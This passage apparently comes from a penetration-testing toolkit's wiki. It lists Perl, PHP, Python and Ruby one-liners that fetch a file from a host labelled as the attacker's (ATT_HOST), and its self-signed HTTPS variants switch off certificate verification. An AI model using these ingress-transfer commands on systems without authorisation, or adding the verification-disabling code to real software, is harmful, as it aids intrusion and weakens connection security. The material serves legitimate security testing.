**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
perl -e 'use Env; use Env qw(URL RFILE); use LWP::Simple; getstore($URL, $RFILE);'; md5sum $PWD/$RFILE;
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_perl_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_perl_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
perl -e 'use Env; use Env qw(URL RFILE); use LWP::UserAgent; $req=LWP::UserAgent->new; $req->ssl_opts(verify_hostname=>0); $req->ssl_opts(SSL_verify_mode=>0); $req->get($URL,":content_file"=>$RFILE);'; md5sum $PWD/$RFILE;
```

## `php` (HTTP; HTTPS)

[https://linux.die.net/man/1/php](https://linux.die.net/man/1/php)

TESTED ON: Kali 2023.2

**NOTE**: file downloaded to current directory

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
php -r '$c=file_get_contents(getenv("URL")); file_put_contents(getenv("RFILE"), $c);'; md5sum $PWD/$RFILE;
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_php_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_php_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
php -r '$a=array("ssl"=>array("verify_peer"=>false,"verify_peer_name"=>false,),); $c=file_get_contents(getenv("URL"), false, stream_context_create($a)); file_put_contents(getenv("RFILE"), $c);'; md5sum $PWD/$RFILE;
```

## `python` (HTTP; HTTPS)

[https://linux.die.net/man/1/python](https://linux.die.net/man/1/python)

TESTED ON: Kali 2023.2

**NOTE**: file downloaded to current directory

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
python2 -c 'from os import environ as e; from urllib import urlretrieve; urlretrieve(e["URL"], e["RFILE"])'; md5sum $PWD/$RFILE;
python3 -c 'from os import environ as e; from urllib.request import urlretrieve; urlretrieve(e["URL"], e["RFILE"])'; md5sum $PWD/$RFILE;
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_python_-_python2_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_python_-_python2_-_2-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_python_-_python3_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_python_-_python3_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=https://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
python2 -c 'from os import environ as e; from urllib import urlretrieve; import ssl; ssl._create_default_https_context=ssl._create_unverified_context; urlretrieve(e["URL"], e["RFILE"])'; md5sum $PWD/$RFILE;
python3 -c 'from os import environ as e; from urllib.request import urlretrieve; import ssl; ssl._create_default_https_context=ssl._create_unverified_context; urlretrieve(e["URL"], e["RFILE"])'; md5sum $PWD/$RFILE;
```

## `ruby` (HTTP; HTTPS)

[https://linux.die.net/man/1/ruby](https://linux.die.net/man/1/ruby)

TESTED ON: Kali 2023.2

**NOTE**: file downloaded to current directory

### (HTTP/HTTPS)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=80;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
export URL=http://$ATT_HOST:$ATT_PORT$ATT_PATH$RFILE;
ruby -e 'require "net/http"; File.write(ENV["RFILE"], Net::HTTP.get(URI.parse(ENV["URL"])))'; md5sum $PWD/$RFILE;
```

**NOTE**: if using HTTPS, replace `http` with `https`

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_ruby_-_1-2.jpg">
  </kbd>
</p>

<p align="center">
  <kbd>
    <img src="https://github.com/lighthouseitsecurity/barabbas/wiki/images/client/lang/dl/barabbas_-_client_-_lang_-_dl_-_ruby_-_2-2.jpg">
  </kbd>
</p>

### (HTTPS with self-signed X.509 certificate)

**1. [CLIENT] open terminal session**

*(open terminal window)*

**2. [CLIENT] specify file transfer parameters**

```
export ATT_HOST=192.168.5.11;
export ATT_PORT=443;
export ATT_PATH=/;
export RFILE=testfile_200MB;
```

**3. [CLIENT] download file**

```
ruby -e 'require "net/http"; https=Net::HTTP.new(ENV["ATT_HOST"], ENV["ATT_PORT"]); https.use_ssl=true; https.verify_mode=OpenSSL::SSL::VERIFY_NONE; res=https.start{|cx| cx.request(Net::HTTP::Get.new(ENV["ATT_PATH"] + ENV["RFILE"]))}; p res; File.write(ENV["RFILE"], res.body);'; md5sum $PWD/$RFILE;
```